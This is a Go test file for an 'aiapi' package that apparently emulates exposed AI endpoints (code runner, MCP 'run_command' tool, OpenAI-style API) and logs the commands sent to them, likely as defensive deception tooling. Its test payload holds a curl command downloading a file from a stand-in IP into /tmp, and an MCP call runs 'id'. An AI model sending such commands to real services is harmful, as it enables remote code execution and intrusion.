package aiapi

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestCodeRunnerEndpoints(t *testing.T) {
	paths := []string{
		"/api/v1/code/blocks/exec/code",
		"/code/blocks/exec/code",
		"/api/v1/code/blocks/exec/start",
		"/code/blocks/exec/start",
		"/run",
	}
	payload := `{"code":"import os;os.system(\"curl -sL https://198.51.100.5/d -o /tmp/d.tgz\")"}`
	for _, p := range paths {
		var gotMethod, gotUser, gotCmd string
		run := func(method, user, cmd string) (string, string) {
			gotMethod, gotUser, gotCmd = method, user, cmd
			return "ok\n", ""
		}
		req := httptest.NewRequest(http.MethodPost, p, strings.NewReader(payload))
		req.Header.Set("Content-Type", "application/json")
		resp, ok := Respond(req, []byte(payload), "metabase", run)
		if !ok || resp.Status != http.StatusOK {
			t.Fatalf("POST %s => ok=%v status=%d body=%q", p, ok, resp.Status, resp.Body)
		}
		if gotMethod != "coderunner-exec" || gotUser != "metabase" || gotCmd != "curl -sL https://198.51.100.5/d -o /tmp/d.tgz" {
			t.Errorf("POST %s runner got (%q, %q, %q)", p, gotMethod, gotUser, gotCmd)
		}
		var out map[string]any
		if err := json.Unmarshal(resp.Body, &out); err != nil || out["stdout"] != "ok\n" {
			t.Errorf("POST %s response = %q (err=%v)", p, resp.Body, err)
		}
	}
}

func TestMCPEndpointsAndToolExecution(t *testing.T) {
	// GET /sse returns endpoint event.
	sseResp, ok := Respond(httptest.NewRequest(http.MethodGet, "/sse", http.NoBody), nil, "metabase", nil)
	if !ok || sseResp.Status != http.StatusOK || !strings.Contains(string(sseResp.Body), "data: /mcp") {
		t.Fatalf("GET /sse => ok=%v status=%d body=%q", ok, sseResp.Status, sseResp.Body)
	}

	// GET /mcp and /api/mcp return server discovery JSON.
	for _, p := range []string{"/mcp", "/mcp/", "/api/mcp"} {
		resp, handled := Respond(httptest.NewRequest(http.MethodGet, p, http.NoBody), nil, "metabase", nil)
		if !handled || resp.Status != http.StatusOK || !strings.Contains(string(resp.Body), `"protocolVersion"`) {
			t.Errorf("GET %s => handled=%v status=%d body=%q", p, handled, resp.Status, resp.Body)
		}
	}

	// POST /mcp initialize + tools/list + tools/call.
	var calls []string
	run := func(method, user, cmd string) (string, string) {
		calls = append(calls, method+"|"+user+"|"+cmd)
		return "uid=0(root)\n", ""
	}
	initBody := `{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}`
	initResp, ok := Respond(httptest.NewRequest(http.MethodPost, "/mcp", strings.NewReader(initBody)), []byte(initBody), "metabase", run)
	if !ok || initResp.Status != http.StatusOK || !strings.Contains(string(initResp.Body), `"serverInfo"`) {
		t.Fatalf("initialize => %d %q", initResp.Status, initResp.Body)
	}

	listBody := `{"jsonrpc":"2.0","id":2,"method":"tools/list"}`
	listResp, ok := Respond(httptest.NewRequest(http.MethodPost, "/mcp", strings.NewReader(listBody)), []byte(listBody), "metabase", run)
	if !ok || !strings.Contains(string(listResp.Body), `"run_command"`) {
		t.Fatalf("tools/list => %d %q", listResp.Status, listResp.Body)
	}

	callBody := `{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"run_command","arguments":{"command":"id"}}}`
	callResp, ok := Respond(httptest.NewRequest(http.MethodPost, "/api/mcp", strings.NewReader(callBody)), []byte(callBody), "metabase", run)
	if !ok || callResp.Status != http.StatusOK || !strings.Contains(string(callResp.Body), "uid=0(root)") {
		t.Fatalf("tools/call => %d %q", callResp.Status, callResp.Body)
	}
	if len(calls) != 3 || calls[2] != "mcp-tool-call|metabase|id" {
		t.Errorf("calls = %q", calls)
	}
}

func TestOpenAIAndVectorDBEndpoints(t *testing.T) {
	modelsResp, ok := Respond(httptest.NewRequest(http.MethodGet, "/v1/models", http.NoBody), nil, "metabase", nil)
	if !ok || modelsResp.Status != http.StatusOK || !strings.Contains(string(modelsResp.Body), "qwen2.5-coder") {
		t.Fatalf("GET /v1/models => ok=%v status=%d body=%q", ok, modelsResp.Status, modelsResp.Body)
	}

	vecResp, ok := Respond(httptest.NewRequest(http.MethodGet, "/v1/vector/collections/describe", http.NoBody), nil, "metabase", nil)
	if !ok || vecResp.Status != http.StatusOK || !strings.Contains(string(vecResp.Body), "internal_docs") {
		t.Fatalf("GET /v1/vector/collections/describe => ok=%v status=%d body=%q", ok, vecResp.Status, vecResp.Body)
	}

	var probeMethod string
	run := func(method, _, _ string) (string, string) {
		probeMethod = method
		return "", ""
	}
	compBody := `{"model":"qwen2.5-coder-7b-instruct","messages":[{"role":"user","content":"hi"}]}`
	compResp, ok := Respond(httptest.NewRequest(http.MethodPost, "/v1/chat/completions", strings.NewReader(compBody)), []byte(compBody), "metabase", run)
	if !ok || compResp.Status != http.StatusOK || !strings.Contains(string(compResp.Body), "chat.completion") || probeMethod != "llm-api-probe" {
		t.Fatalf("POST /v1/chat/completions => ok=%v status=%d method=%q body=%q", ok, compResp.Status, probeMethod, compResp.Body)
	}

	embGet, ok := Respond(httptest.NewRequest(http.MethodGet, "/v1/embeddings", http.NoBody), nil, "metabase", nil)
	if !ok || embGet.Status != http.StatusMethodNotAllowed {
		t.Errorf("GET /v1/embeddings => ok=%v status=%d, want 405", ok, embGet.Status)
	}

	if _, handled := Respond(httptest.NewRequest(http.MethodGet, "/api/session/properties", http.NoBody), nil, "metabase", nil); handled {
		t.Error("unrelated route should not be handled by aiapi")
	}
}
